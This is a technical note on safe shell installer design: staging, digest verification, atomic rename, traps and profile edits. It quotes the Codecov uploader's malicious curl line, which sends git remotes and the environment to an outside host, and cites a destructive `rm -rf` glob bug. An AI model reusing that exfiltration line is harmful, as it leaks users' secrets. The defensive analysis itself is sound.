---
type: concept
track: [sde, distinguished]
level:
status: solid
last_reviewed:
sources:
  - "https://pubs.opengroup.org/onlinepubs/9799919799/utilities/V3_chap02.html"
  - "https://pubs.opengroup.org/onlinepubs/9799919799/utilities/sh.html"
  - "https://pubs.opengroup.org/onlinepubs/9799919799/utilities/mv.html"
  - "https://pubs.opengroup.org/onlinepubs/9799919799/utilities/cd.html"
  - "https://pubs.opengroup.org/onlinepubs/9799919799/idx/utilities.html"
  - "https://pubs.opengroup.org/onlinepubs/9799919799/functions/rename.html"
  - "https://man7.org/linux/man-pages/man2/rename.2.html"
  - "https://man7.org/linux/man-pages/man2/open.2.html"
  - "https://man7.org/linux/man-pages/man1/mktemp.1.html"
  - "https://man.freebsd.org/cgi/man.cgi?query=mktemp&sektion=1"
  - "https://man.freebsd.org/cgi/man.cgi?query=install&sektion=1"
  - "https://raw.githubusercontent.com/coreutils/coreutils/master/src/install.c"
  - "https://raw.githubusercontent.com/coreutils/coreutils/master/src/mktemp.c"
  - "https://raw.githubusercontent.com/rust-lang/rustup/master/rustup-init.sh"
  - "https://rust-lang.github.io/rustup/installation/other.html"
  - "https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh"
  - "https://docs.brew.sh/Installation"
  - "https://raw.githubusercontent.com/nvm-sh/nvm/master/install.sh"
  - "https://astral.sh/uv/install.sh"
  - "https://raw.githubusercontent.com/curl/curl/master/docs/cmdline-opts/fail.md"
  - "https://raw.githubusercontent.com/curl/curl/master/docs/cmdline-opts/proto.md"
  - "https://raw.githubusercontent.com/curl/curl/master/docs/cmdline-opts/retry.md"
  - "https://raw.githubusercontent.com/curl/curl/master/docs/cmdline-opts/disable.md"
  - "https://raw.githubusercontent.com/curl/curl/master/docs/libcurl/libcurl-errors.md"
  - "https://www.debian.org/doc/debian-policy/ch-maintainerscripts.html"
  - "https://about.codecov.io/security-update/"
  - "https://github.com/ValveSoftware/steam-for-linux/issues/3671"
  - "https://specifications.freedesktop.org/basedir-spec/latest/"
  - "https://refspecs.linuxfoundation.org/FHS_3.0/fhs/ch04s09.html"
  - "https://no-color.org/"
  - "https://zsh.sourceforge.io/Doc/Release/Options.html"
  - "https://git.kernel.org/pub/scm/utils/dash/dash.git/plain/src/main.c"
  - "https://raw.githubusercontent.com/openssl/openssl/OpenSSL_1_1_1-stable/apps/dgst.c"
  - "https://api.github.com/repos/ValveSoftware/steam-for-linux/issues/3671/comments"
---

# Installer Script Design

> [!summary] Claim
> An installer script is a program whose own bytes arrive over a network and whose job is to change someone else's machine, so a safe one has a fixed shape: define everything and run nothing until `main` on the last line, check everything before touching anything, stage privately, verify the staged bytes against a digest that came by another route, publish with one rename under a lock, and make every step safe to repeat, interrupt, and reverse.

Part of [Build, Packaging, and Bootstrap](README.md) in [Shell and Unix Engineering](../README.md).

## TL;DR

- Mechanism: seven phases (preflight, lock, stage, verify, publish, integrate, cleanup) with one commit point, a `rename(2)` through `mv -f` inside a single filesystem, so a reader sees the old file or the new one and an interrupt before it changes nothing durable (`(POSIX.1-2024 XSH rename)`, `(rename(2) man page)`; lab `install-one.sh`).
- Rule: verify the private staged copy, not the original path, against a pinned SHA-256, and fail closed when no hashing tool exists (lab exit code 4), because an installer that skips verification when `sha256sum` is missing installs unverified bytes (uv's `verify_checksum`, as fetched 2026-11-28).
- Trap: one empty variable turns `rm -rf "$dir/"*` into a glob of `/*` (Steam for Linux, issue 3671, 2015), and one later `trap ... EXIT` silently replaces the cleanup you registered first (`(POSIX.1-2024 XCU 2.15 trap)`, lab tests in `installer-shell-facts.bats`).
- Portability fact: POSIX defines neither `mktemp`, `install`, `sha256sum`, nor `curl` (`(POSIX.1-2024 Utilities index)`), so every installer is POSIX `sh` plus a declared tool list, and `local`, `$'...'`, and `"$@"` under `set -u` are the language features that split shells.
- When not to use it: whenever a package, a Nix derivation, a container image, or a signed static binary exists for the target, or when you need dependency resolution, set-level rollback, or fleet management; keep the script as a thin bootstrap that detects the platform and fetches the real installer, which is what `rustup-init.sh` does.

## Mental model

```mermaid
flowchart TD
  Start["script arrives<br/>functions defined only<br/>main runs on the last line"] --> Pre["preflight<br/>arguments, tools, platform, prefix<br/>no side effects"]
  Pre -->|"bad input: exit 2<br/>no hasher: exit 4"| Nothing["nothing changed"]
  Pre --> Lock["lock<br/>mkdir PREFIX/.install-lock"]
  Lock -->|"held: exit 5"| Nothing
  Lock --> Stage["stage<br/>mktemp -d PREFIX/.stage.XXXXXX<br/>copy source into the stage"]
  Stage --> Verify["verify<br/>sha256 of the staged copy<br/>equals the pinned digest"]
  Verify -->|"mismatch: exit 3"| Clean["cleanup trap<br/>remove own stage and own lock"]
  Verify --> Publish["publish<br/>chmod 0755<br/>mv -f stage/tool PREFIX/tool"]
  Publish --> Integrate["integrate<br/>marked profile block<br/>PATH guard"]
  Integrate --> Clean
  Clean --> Status["exit status<br/>0, 1, 2, 3, 4, 5, or 128+N"]
```

Everything left of `publish` is disposable: the stage and the lock are private to this run, and the cleanup trap removes exactly what this run created and nothing else.
The arrows into `nothing changed` are the point of the preflight phase, which refuses bad arguments, a missing hasher, or a held lock before any file exists.
The `verify` arrow into `cleanup` shows that a failed check still runs the same exit path as a success, so there is one place that removes state.
`publish` is the only step that touches the live path, and it is one `rename(2)`, so an observer never sees a half-written tool.
`integrate` comes after `publish` on purpose: editing a profile for a tool that failed to install leaves a dangling `PATH` entry, while a published tool with no profile edit is merely not yet on the `PATH`.

## How it works

### 1. What runs, and when: define first, run last

A shell executes a script one complete command at a time: "once a complete_command has been recognized by the grammar ... the complete_command shall be executed before the next complete_command is tokenized and parsed" (`(POSIX.1-2024 XCU 2.3)`, last paragraph).
dash's main loop shows it: `cmdloop()` calls `parsecmd()` and then `evaltree()` for each top-level command before reading the next (dash `src/main.c`, `cmdloop`, as fetched 2026-11).
So a copy of an installer cut short by the network runs every top-level command it contains.
The author's defence is structural, and the shipped installers use two shapes (all as fetched 2026-11-28):

| Installer | Shape | Why a cut is harmless |
|---|---|---|
| nvm `install.sh` | one `{ ... }` group from line 3 to the last line | a brace group is a single compound command, so an incomplete one is a syntax error before anything runs |
| rustup `rustup-init.sh` | functions, then `case ... main "$@" \|\| exit 1 ;; esac` on the last lines | the functions are definitions; only the final `case` runs anything |
| uv `install.sh` | functions, then `download_binary_and_run_installer "$@" \|\| exit 1` on the last line | same as rustup |
| the lab's `install-one.sh` | functions, then `main ${1+"$@"}` | same; the lab cuts the file at each of its 159 line boundaries and none publishes (lab test) |

The delivery mechanics, the byte-level sweep, and the server-side attacks are in [[Piped-Installers]]; this note keeps the author's side: put arguments before the final call, because a cut inside the last line can turn `main "$@"` into `main`, which still runs, with no arguments.

### 2. Preflight: refuse before the first side effect

Preflight is every check that needs no write.
The lab's `do_install` does them in a fixed order, and each failure has its own exit code, so a caller can tell a typo from a tampered download:

| Check | Exit | Why it is first |
|---|---|---|
| source and prefix are absolute paths, prefix is not `/` | 2 | a relative path that starts with `-` becomes an option; a prefix of `/` makes `PREFIX/tool` be `/tool` |
| the digest is exactly 64 lowercase hex characters | 2 | an uppercase digest would otherwise fail later as a mismatch and look like tampering |
| the source is a regular file; the prefix exists | 1 | cheap and local |
| a SHA-256 tool works (`sha256_of /dev/null`) | 4 | the verifier must be known to work before any state exists |

Real installers validate the same things at larger scale.
Homebrew's `install.sh` requires an absolute prefix and aborts on `/`, `/usr/`, any whitespace or colon, `//`, `/./`, and `/../` (`case "${HOMEBREW_PREFIX}/" in / | /usr/ | *[[:space:]:]* | *//* | */./* | */../*)`), and requires a custom prefix to be no longer than the default, 13 characters for `/opt/homebrew` and 26 for `/home/linuxbrew/.linuxbrew` (as of 2026-11; the script gives no reason for the length rule).
It also pins the system tools it calls by absolute path (`/usr/bin/stat`, `/bin/chmod`, `/usr/bin/install`), while rustup and uv call `uname`, `mktemp`, `chmod` by name after a `need_cmd` check that is `command -v "$1" >/dev/null 2>&1` (`(POSIX.1-2024 XCU command)`).
That is a real trade-off: absolute paths defeat `PATH` hijacking and break on Nix, Alpine, and any layout where the tool lives elsewhere, which is why rustup's own `get_architecture` calls `/usr/bin/uname` only on SunOS, where a coreutils `uname` earlier in `PATH` "has historically sometimes printed the wrong value" (rustup-init.sh comment, as fetched).

Under `set -u` the installer must not assume the environment is complete.
uv computes `HOME` itself when it is unset, through `getent passwd`, citing a user report (`get_home` in uv `install.sh`), and Homebrew sets `USER` from `id -un` when it is missing.
posh aborts on an empty `"$@"` under `set -u` although POSIX exempts `@` and `*` (`(POSIX.1-2024 XCU 2.15 set)`, option `-u`), so the lab's last line is `main ${1+"$@"}` and the facts test asserts that exact split.

### 3. Platform detection

`uname -s` and `uname -m` are POSIX (`(POSIX.1-2024 XCU uname)`), and their values are not: `x86_64` and `amd64` name one CPU, `aarch64` and `arm64` another, and a process translated by Rosetta 2 on Apple silicon reports `x86_64` (rustup-init.sh comment).
rustup and uv both fix the last case by asking the kernel: on Darwin, if `uname -m` is `x86_64` and `sysctl hw.optional.arm64` reports `: 1`, the real machine is arm64, and the comment says `uname -m` "can lie due to Rosetta shenanigans" (rustup-init.sh and uv `install.sh`, `get_architecture`).
The lab's `detect-target.sh` does the same with `sysctl -n hw.optional.arm64` and its tests stub `sysctl` to prove both outcomes.
`uname` cannot see the C library: rustup decides glibc or musl with `ldd --version 2>&1 | grep -q musl`, and reads the ELF header of `/proc/self/exe` (`head -c 5` against `\177ELF\001` or `\002`) to learn 32 versus 64 bits, so it can detect a "64-bit linux with 32-bit userland" (rustup-init.sh comment), where `uname -m` names the kernel and not the shell's own userland.
Unknown values must fail with the value in the message (`unsupported CPU: riscv64`), never fall through to a default, because the fallback is a binary that will not execute.

### 4. Acquire: what the download command must say

rustup's download line is `curl --retry 3 -C - --proto '=https' --tlsv1.2 --silent --show-error --fail --location URL --output FILE` (the retry words only when `curl --help` lists them; `get_ciphersuites_for_curl` may add `--ciphers`), and the flags each earn their place from curl's own documentation:

- `--fail` exits 22 on an HTTP status of 400 or more and prints no body; without it curl "does not consider HTTP response codes to indicate failure", so a 404 page would be written to the file and executed as the installer; the same page warns that "this method is not fail-safe", with 401 and 407 as the examples (curl `fail.md`).
- `--proto '=https'` permits only HTTPS and "Unknown and disabled protocols produce a warning" instead of an error, so a script can state the restriction on any curl build (curl `proto.md`).
- `--retry N` waits one second and doubles up to ten minutes, honours `Retry-After`, and retries only transient errors (408, 429, 500, 502, 503, 504, 522, 524); it removes data an earlier attempt wrote to an `--output` file but "cannot do that for data written to stdout, a pipe or a shell redirect", so a retry after a mid-body timeout can duplicate data (curl `retry.md`).
  That is the reason to download to a file and then run it.
- `-q` "as the first parameter" skips `.curlrc`, which nvm uses so a user's config cannot change the download (nvm `nvm_download`; curl `disable.md`).

The error mapping is worth copying: rustup greps curl's message for a trailing 404 and says `installer for platform 'X' not found, this may be unsupported` instead of a curl error, and uv tries a list of mirror base URLs in order before giving up (`ARTIFACT_DOWNLOAD_URLS`).
Where `curl` is missing both fall back to `wget`, and rustup avoids a snap-packaged curl (it prefers `wget`, or stops with an explanation) because that curl lacks permissions.

### 5. Verify: the trust root decides everything

A digest only proves integrity relative to where the digest came from.
Three placements exist, in rising strength:

| Placement | Example | Defends against |
|---|---|---|
| digest fetched next to the file, same origin | `app.tar.gz` and `app.tar.gz.sha256` on one host | transport corruption only; an attacker who replaces one replaces both |
| digest embedded in the installer script | uv's 18 per-artifact `_checksum_value` SHA-256 strings for 0.13.10 | a tampered release asset, if the script itself is trusted; the trust root is the TLS session that delivered the script |
| digest or signature from a separate channel, pinned by the caller | the caller passes the digest as the lab's fourth argument | a tampered script host as well |

The Codecov Bash Uploader incident is the case where this mattered.
Between 2021-01-31 and 2021-04-01 a third party altered the uploader script on Codecov's own host; the added line was `curl -sm 0.5 -d "$(git remote -v)<<<<<< ENV $(env)" https://<redacted>/upload/v2 || true`, and Codecov counted "108 windows of time" in which the malicious script was served.
Its notice states that "if you conducted a checksum comparison before using our Bash Uploaders ... this issue may not impact you", which holds only when the compared digest came from somewhere the attacker could not edit (Codecov security update, 2021-04-15, as fetched 2026-11-28).

Two implementation rules follow, and both are in the lab:

- Verify the private staged copy, not the original path.
  `install-one.sh` copies the source into a mode 0700 stage and hashes `stage/tool`, so a swap of the source between check and use cannot publish unverified bytes; the lab test replaces `cp` with a stub that writes garbage and shows the install stops with exit 3.
- Fail closed.
  uv's `verify_checksum` prints `skipping sha256 checksum verification (it requires the 'sha256sum' command)` and returns 0 when `sha256sum` is absent, so on a host without it the install proceeds unverified (uv `install.sh`, lines 2123 to 2128, as fetched; stock macOS has `/sbin/sha256sum`, measured here on macOS 27.3, so the case is a minimal Linux image rather than a Mac).
  The lab's `sha256_of` tries `sha256sum`, then `shasum -a 256`, then `openssl dgst -sha256`, and returns 127 when none exists; the caller turns that into exit 4 before any state is created.
  The lab proves exit 4 with a `PATH` that links every command except those three, not with an empty `PATH`: yash 2.58.1 runs a regular built-in such as `[` or `printf` only when a `PATH` search finds a command of that name, so with an empty `PATH` it printed ``no such command `['`` and the installer never reached its check (measured in the matrix, Alpine image, 2026-12-03).

The three tools format their answers differently, measured here with `printf abc`: `sha256sum` and `shasum -a 256` print `HEX  -`, and `openssl dgst -sha256` prints `SHA2-256(stdin)= HEX` (OpenSSL 4.1.0 on this host); OpenSSL 1.1.1 prints `(stdin)= HEX`, because its `do_fp` gets no digest name for standard input (`apps/dgst.c` on the `OpenSSL_1_1_1-stable` branch), and macOS `/usr/bin/openssl`, LibreSSL 3.3.6, prints the bare `HEX` (measured here).
The lab therefore reads the first word for the first two and the last word for `openssl`, which is the whole line when LibreSSL prints only the digest, and it hashes through standard input so the file name never appears in the output.

### 6. Stage and publish: one rename, same filesystem

`rename(2)` "atomically replace[s]" an existing `newpath`, so another process sees the old or the new file and never a gap, and it fails with `EXDEV` when the two paths are on different mounted filesystems (rename(2) man page, DESCRIPTION and ERRORS).
`mv` hides that failure: across filesystems it copies and then removes, and POSIX says that if the copy "is prematurely terminated by a signal or error, mv may leave a partial copy" (`(POSIX.1-2024 XCU mv, CONSEQUENCES OF ERRORS)`).
So the stage must live on the destination's filesystem, which is why the lab runs `mktemp -d "$prefix/.stage.XXXXXX"` and uv creates `tmp.XXXXXXXXXX` directories inside each install directory first: its comment says the install directories "may be on a different filesystem to the temporary directory", that a slow cross-filesystem move "increases the chance of an interruption leading to a broken installation", and that the final `mv` within one filesystem "should be very fast" (uv `install.sh`, `install` function).

Three details decide whether the rename is safe:

- Replacing a running executable.
  Opening it for writing fails with `ETXTBSY` while it is executing (open(2) man page, ERRORS), but a rename replaces the directory entry and leaves the running process on the old inode; the lab holds a descriptor open on the old file across the install and reads the old bytes afterwards.
  GNU `install` takes the other route: `cp_option_init` sets `unlink_dest_before_opening = true` (coreutils `src/install.c`), so it removes the destination and creates a new one, which also succeeds on a running binary but leaves a moment with no file at the path.
- A symlink at the destination.
  `mv -f stage link` where `link` is a symlink to a directory moves `stage` into that directory, because the first form of `mv` applies only when the target "is not a symbolic link referring to an existing directory" (`(POSIX.1-2024 XCU mv, DESCRIPTION)`); the lab proves it on every shell and `install-one.sh` refuses any destination that is a symlink or not a regular file.
- The mode.
  `mktemp` creates directories "u+rwx, minus umask restrictions" (GNU man page), so the stage is private at any umask, and the lab creates the stage under `umask 077`, so a copied file is at most mode 0700 and carries nothing of the release's intended mode; the lab sets `chmod 0755` before the rename, and the test publishes under `umask 077` and checks `-rwxr-xr-x`.

A single file is the easy case.
A tool of many files has no atomic publish: uv moves each binary from its staging directory with a separate `mv`, and its comment concedes "there's still a possibility of interruption here" (uv `install.sh`).
The robust layout for a set is a versioned directory populated off to the side plus one symlink, but the final swap has the symlink-to-directory trap above, which `mv -T` (GNU, and BusyBox) or `mv -h` (BSD) avoid and POSIX does not provide (measured: `mv -T new cur` with both names symlinks to directories repoints `cur` under GNU coreutils 9.7 in the Debian 13 matrix image and BusyBox 1.37.0 in the Alpine image, and macOS `/bin/mv -h` does the same on the host), so a portable installer builds the new link under a temporary name and refuses to proceed if it cannot rename it over the old link as a non-directory.
That boundary is where a staff engineer stops writing shell (see The principal's view).

### 7. Locking and cleanup

`mkdir` is the portable test-and-set: it either creates the directory or fails because it exists, in one step (`(POSIX.1-2024 XSH mkdir, ERRORS: EEXIST)`), so `mkdir "$prefix/.install-lock"` serialises two installers, and a failure exits 5 without touching the lock, which belongs to the other run.
The failure mode is a stale lock after `SIGKILL` or power loss, which no trap can fix; [[Locking-and-Stale-Locks]] covers stale detection and why the installer here chooses to refuse rather than steal.

Cleanup is one function bound to `EXIT`, plus signal traps that turn a signal into an exit:

```sh
cleanup() {
  result=$1
  trap - EXIT
  bad=0
  if [ -n "$stage" ]; then
    rm -f "$stage/tool" || bad=1
    rmdir "$stage" || bad=1
  fi
  if [ -n "$lock" ]; then
    rmdir "$lock" || bad=1
  fi
  if [ "$bad" -ne 0 ]; then
    printf 'install-one: cleanup failed\n' >&2
    [ "$result" -ne 0 ] || result=1
  fi
  exit "$result"
}

arm_traps() {
  trap 'cleanup "$?"' EXIT
  trap 'exit 129' HUP
  trap 'exit 130' INT
  trap 'exit 143' TERM
}
```

- The `EXIT` condition occurs "when the shell terminates normally" and only "may occur" when a signal kills it with the default action (`(POSIX.1-2024 XCU 2.15 trap)`), so `HUP`, `INT`, and `TERM` are trapped to `exit 129`, `130`, and `143`, which runs the `EXIT` trap.
- A trap does not interrupt a foreground command: it "shall not be executed until after the foreground command has completed" (`(POSIX.1-2024 XCU 2.12)`), so a signal sent during `mv` is handled after `mv` returns, which the lab proves by having a stub `mv` signal its parent.
- `cleanup` removes the lock only if `lock` is set, and `lock` is set only after this run's `mkdir` succeeded, so the held-lock path cannot delete another installer's lock.
- The handler's exit code is a number, not a re-raised signal, so a caller sees `143` rather than "killed by SIGTERM"; [[Cleanup-Traps-and-Re-Raising-Signals]] covers when to re-raise.
- Of the four installers read here, rustup, uv, and nvm set no `trap` at all (zero `trap` lines in each file as fetched), so a Ctrl-C during their downloads leaves the temporary directory behind; Homebrew sets three, all on `EXIT`.

There is exactly one `EXIT` action per shell: "The action of trap shall override a previous action" (`(POSIX.1-2024 XCU 2.15 trap)`), so a library function that sets its own `EXIT` trap silently deletes the caller's cleanup.
Homebrew's answer, visible in its source, is to set each later `EXIT` trap inside a `( ... )` subshell, where it applies only to that subshell because "when a subshell is entered, traps that are not being ignored shall be set to the default actions" (the `clt_placeholder` and `paths_file` blocks; the lab test shows `child-after-parent`).
Native zsh differs: an `EXIT` trap set inside a function runs when the function returns unless the `POSIX_TRAPS` option is set, which `emulate sh` and `emulate ksh` set (zsh manual, Options, `POSIX_TRAPS`; measured here on zsh 5.9.2: `B-A` natively, `-B` under `--emulate sh`).
Because `install-one.sh` arms its traps inside `arm_traps`, native zsh ran `cleanup` as soon as `arm_traps` returned and the install exited 0 having done nothing, so the script starts with `[ -n "${ZSH_VERSION-}" ]` and `emulate -R sh`, after which the lab passes under native zsh too (measured here on zsh 5.9.2 and in the Alpine matrix image, 2026-12-03).
`profile-block.sh` names its saved awk status `awk_status`, not `status`, because native zsh keeps `status` as a read-only alias of `$?` and the assignment failed with `read-only variable: status` (measured in the Alpine matrix image, zsh 5.9).

### 8. Integrate: editing the user's startup files

Editing a profile is the one step that changes files the user owns and edits by hand, so the design goal is a change that is idempotent, located, and reversible.
The real installers show the options:

- nvm detects the profile from the invoking login shell (`~/.bashrc`, `~/.bash_profile`, `~/.bash_login` for bash; `${ZDOTDIR:-$HOME}/.zshrc` or `.zprofile` for zsh; a fallback list otherwise), skips editing when `PROFILE=/dev/null`, ignores comment lines when asking whether its line is already there (`nvm_profile_has_line` strips `#` comments first), and appends a newline first when the file does not end in one (`tail -c 1`).
- uv writes the `PATH` logic into its own script, `$HOME/.local/bin/env`, and adds only one line to the profiles, `. "$env_script"`, detected with `grep -F` for both the `.` and `source` spellings; the env script guards with `case ":${PATH}:" in *:"$dir":*) ;; *) export PATH="$dir:$PATH" ;; esac`, and the installer edits no profile at all when the directory is already on `PATH` (`UV_NO_MODIFY_PATH=1` also disables it).
  Its `add_install_dir_to_path` picks the first file that exists from a list, else creates the first name, and is called for `.profile`, for `.zshrc .zshenv`, and for a fish `conf.d` file; a separate `shotgun_install_dir_to_path` handles `.profile .bashrc .bash_profile .bash_login` and, in its own comment's words, writes "to all provided files that exist rather than just the first", falling back to creating the first name when none exists (uv `install.sh`, as fetched 2026-11-28).

The lab's `profile-block.sh` takes the marker route: a begin and end line around the installer's text, found with `grep -qxF` (whole-line, fixed-string, both POSIX).
Its decisions, each with a test:

- `add` is a no-op if the begin marker is present, and a file with no trailing newline gets one before the block, so the marker is never glued to the user's last line.
- `remove` runs `awk` over the file and, when a begin marker has no end marker, keeps every line and fails with exit 1 instead of deleting to end of file, which is what a naive `sed '/begin/,/end/d'` does.
- Writes go through `>>` and `cat tmp > file`, never `mv tmp file`, so a dotfile that is a symlink into a dotfiles repository stays a symlink and keeps its mode, owner, and inode; the trade-off is that an in-place rewrite is not crash-atomic ([[Atomic-Writes]]).
  `add` is append-only, which cannot lose data; only `remove` rewrites.
- It does not refresh a block whose content has changed, which is why uv's indirection (a stable line that sources a rewritable file) is the better design for anything that may move.

Which file a given shell actually reads is [[Startup-File-Decision-Table]]; managing the result with a dotfiles tool is [[Dotfiles-Managers]]; `PATH` ordering is [[PATH-Management-and-path_helper]].

### 9. Interaction: standard input is the script

Under `curl ... | sh` standard input is the script, so a prompt that does `read answer` consumes script text.
POSIX requires the shell to leave the descriptor "directly after the command it has read" for a child that reads it (`(POSIX.1-2024 XCU sh, STDIN)`), so a child such as `cat` reads the remaining script text.
rustup's answer is to read the terminal: when `-t 0` is false and `--yes` is absent it runs the real installer with `< /dev/tty`, and if standard output is not a terminal either it stops with `Unable to run interactively. Run with -y to accept defaults`.
Homebrew decides interactivity from the environment (`NONINTERACTIVE`, `CI`, `INTERACTIVE`) and from `-t 0`, refuses contradictory settings (`INTERACTIVE` with `CI`; `INTERACTIVE` with `NONINTERACTIVE`), and tells the user which rule fired.
Debian's policy sets the same bar for packages: "Maintainer scripts are not guaranteed to run with a controlling terminal ... They must be able to fall back to noninteractive behavior" (Debian Policy 6.3).

The lab's `confirm-install.sh` encodes the contract in four exit codes and never reads standard input: `--yes` proceeds, an answer comes from `${INSTALL_TTY:-/dev/tty}`, no readable answer source exits 3 with `no terminal to ask on; re-run with --yes`, and a test feeds `y` on standard input to prove it is ignored.
It fails closed on purpose: Homebrew treats `NONINTERACTIVE` as consent, which is right for CI and wrong for a script someone piped into a shell on a terminal they closed.

### 10. Privilege

Prefer a prefix the user owns: `~/.local/bin` is the XDG convention for user executables (`$HOME/.local/bin`, XDG Base Directory spec, as fetched), and `/usr/local` is the FHS place for "locally installed software" that must not live in `/usr` (FHS 3.0, 4.9).
Escalate one command at a time, never the whole script.
Homebrew's `execute_sudo` runs the command unprivileged first and only then through `sudo`; `have_sudo_access` probes with `sudo -n -k -l` under `LC_ALL=C`, treats "is not in the sudoers file", "is not allowed to run sudo on", "may not run sudo on", and "must be owned by uid 0 and have the setuid bit set" as a permanent no, uses `-n` in non-interactive mode and `-A` when `SUDO_ASKPASS` is set, and registers `trap '/usr/bin/sudo -k' EXIT` so it does not leave a warm credential cache it did not find.
It also refuses to run as root unless a container marker exists (`/.dockerenv`, `/run/.containerenv`, or a matching cgroup name), because a root install creates root-owned files in the user's tree.
Never document `curl ... | sudo sh`; document the unprivileged form and the one privileged command.
[[sudo-and-sudoers]] and [[Dropping-Privileges]] carry the mechanics.

### 11. Contract: output, exit codes, receipts, uninstall

An installer is also an interface, so fix it:

- Diagnostics to standard error, results to standard output, colour only when `-t` says the stream is a terminal and `NO_COLOR` is absent ("when present and not an empty string", no-color.org); Homebrew gates on `-t 1`, rustup on `-t 2` plus a `TERM` pattern.
- A documented exit-code table, because callers script against it ([[Exit-Code-Contracts]]): the lab uses 0 done, 1 runtime failure, 2 usage, 3 digest mismatch, 4 no hasher, 5 lock held, and `128+N` for a signal.
- Every environment override has a flag and the reverse (`--no-modify-path` and `UV_NO_MODIFY_PATH`), and a `--yes`/`--dry-run` pair ([[Dry-Run-and-Apply]]).
- A record of what was done: uv writes a receipt, JSON with `install_prefix`, `binaries`, `modify_path`, and `provider`, under `${XDG_CONFIG_HOME:-$INFERRED_HOME/.config}/uv`, where `INFERRED_HOME` is the home directory the script computed, which a later updater can read instead of guessing (the script writes it; no reader was examined).
- A symmetric uninstall that touches only what the installer made: the lab removes `PREFIX/tool` through `rm -f "${prefix:?}/tool"`, refuses a directory, and exits 0 when already gone.

### 12. Where packages take over

A Debian package splits the work: `dpkg` places the files, and the maintainer scripts `preinst`, `postinst`, `prerm`, and `postrm` do only configuration.
Policy still asks the scripts for what this note builds by hand: exit non-zero on error ("you almost always need to use `set -e`"), be idempotent ("it doesn't bomb out or cause any harm, but just ensures that everything is the way it ought to be", 6.2), run without a terminal (6.3), and not reset `PATH` (6.1).
The installer script has to be both dpkg and the maintainer script, with none of dpkg's file database, dependency solver, or upgrade ordering, which is the reason to use a package when one exists ([[Debian-Maintainer-Scripts]], [[Homebrew-Formulas]], [[writeShellApplication]], [[Nix-Builders-and-stdenv-Phases]], and [[Autoconf-and-configure]] for the build-time half of the same problem).

## Numbers and limits

| Quantity | Value | Source and date |
|---|---|---|
| Exit codes of the lab installer | 0 done, 1 failure, 2 usage, 3 mismatch, 4 no hasher, 5 lock held, 129/130/143 for HUP/INT/TERM | `install-one.sh` and its tests, produced by the lab |
| Line boundaries at which a truncated copy of `install-one.sh` is run | 159 cuts, 0 publish | lab test, dash 0.5.13.6 (Homebrew) on macOS, 2026-12-03 |
| SHA-256 of `abc` and of the empty input | `ba7816bf...0015ad` and `e3b0c442...b855` | lab test (the published FIPS 180 vectors) |
| `rustup-init.sh` | 30102 bytes, 933 lines, 0 `trap` lines | `wc` and `grep` on the fetched file, 2026-11-28 |
| uv `install.sh` (0.13.10) | 71308 bytes, 2191 lines, 18 embedded SHA-256 values, 0 `trap` lines | same |
| Homebrew `install.sh` | 35670 bytes, 1243 lines, 3 `EXIT` traps (2 in subshells) | same |
| nvm `install.sh` (v0.41.0) | 21980 bytes, 627 lines, 0 `trap` lines | same |
| Homebrew prefix length limit | no longer than the default: 13 characters (`/opt/homebrew`), 26 (`/home/linuxbrew/.linuxbrew`) | script and `printf \| wc -c`, 2026-11-28 |
| Homebrew minimums | git 2.7.0, curl 7.41.0, glibc 2.13 (Linux), macOS 15.0 oldest supported | script, as of 2026-11 |
| rustup download retries | `--retry 3`, plus `-C -` when `curl --help` lists `--continue-at` | script, as of 2026-11 |
| curl `--retry` backoff | 1 s, doubling, capped at 10 min; transient: timeout, 408, 429, 500, 502, 503, 504, 522, 524; `Retry-After` honoured since 7.66.0 | curl `retry.md`, 2026-11-28 |
| curl exit codes that matter | 22 `--fail` HTTP error, 18 short transfer, 52 empty reply, 56 receive failure | libcurl-errors, 2026-11-28 |
| `mktemp` template | GNU needs at least 3 consecutive `X` in the last component; FreeBSD documents six `X`; use `XXXXXX` | GNU `mktemp.c` and man page, FreeBSD man page |
| Debian maintainer scripts | 4: `preinst`, `postinst`, `prerm`, `postrm` | Debian Policy 4.7.4.1, section 6.1 |
| Codecov Bash Uploader exposure | 2021-01-31 to 2021-04-01, 108 windows of time | Codecov security update, 2021-04-15 |
| Lab size | 51 tests in 5 files, all passing under dash 0.5.13.5 (Homebrew) | lab run, 2026-11-28 |

## Portability

The lab asserts the cells marked "lab"; the full suite was run only under dash on the host, so the other shells' cells were measured by hand in the shell matrix images (as of 2026-11).
"measured here" means dash 0.5.13.5 (Homebrew), bash 5.3.15, macOS `/bin/bash` 3.2.57, zsh 5.9.2, or macOS ksh93u+ 2012 on the macOS 27.3 host; "measured in the matrix" means Debian 13 (dash, bash, ksh93u+m 1.0.10, mksh R59, posh 0.14.1, zsh) or Alpine 3.22 (BusyBox 1.37.0 ash, yash).

| Item | POSIX sh and dash | bash 3.2 (macOS `/bin/sh`) and current bash | zsh native / `--emulate sh` | ksh93, mksh, yash | posh | BusyBox ash |
|---|---|---|---|---|---|---|
| `command -v` as `need_cmd` | required, XCU command (lab) | same (lab) | same (lab) | same (lab) | same (lab) | same (lab) |
| `set -u` with an empty `"$@"` | exempt, XCU 2.15 set; ok (lab; measured in the matrix) | ok (lab; measured in the matrix) | ok (lab; measured in the matrix) | ok (lab; measured in the matrix) | aborts: `@: parameter not set`, use `${1+"$@"}` (measured in the matrix) | ok (lab; measured in the matrix) |
| `EXIT` trap set in a function | replaces the global trap (spec; lab; measured in the matrix) | replaces (lab; measured here) | native: runs at function exit, `B-A`; `--emulate sh`: replaces, `-B` (lab; measured here, zsh manual `POSIX_TRAPS`) | replaces (lab; measured in the matrix) | replaces (lab; measured in the matrix) | replaces (lab; measured in the matrix) |
| `EXIT` trap set in a `( )` subshell | runs at subshell end, parent's kept (spec; lab) | same (lab) | same (lab; measured here) | same (lab; measured in the matrix) | parent's kept, but `( trap '...' EXIT )` with no other command never runs its trap; `( trap '...' EXIT; : )` does (lab; measured in the matrix) | same (lab; measured in the matrix) |
| `$'...'` | not in dash or posh (matrix) | yes | yes | yes in ksh93, mksh, yash | no | yes, but no `\e` or `\u` (matrix); installers use `printf '\033'`, byte 27 (lab) |
| `local` | not POSIX; "the common `local` extension" (rustup-init.sh comment); dash has it (measured here) | yes (same comment) | yes (same comment) | ksh93 has none (`local: not found` in ksh93u+m 1.0.10 and ksh93u+ 2012, measured), so rustup and uv alias it to `typeset`, which makes variables global with `f()` syntax; mksh predefines the alias as `\builtin typeset` (rustup-init.sh comment; measured in the matrix); yash has it (measured in the matrix) | yes (measured in the matrix) | yes (measured in the matrix) |
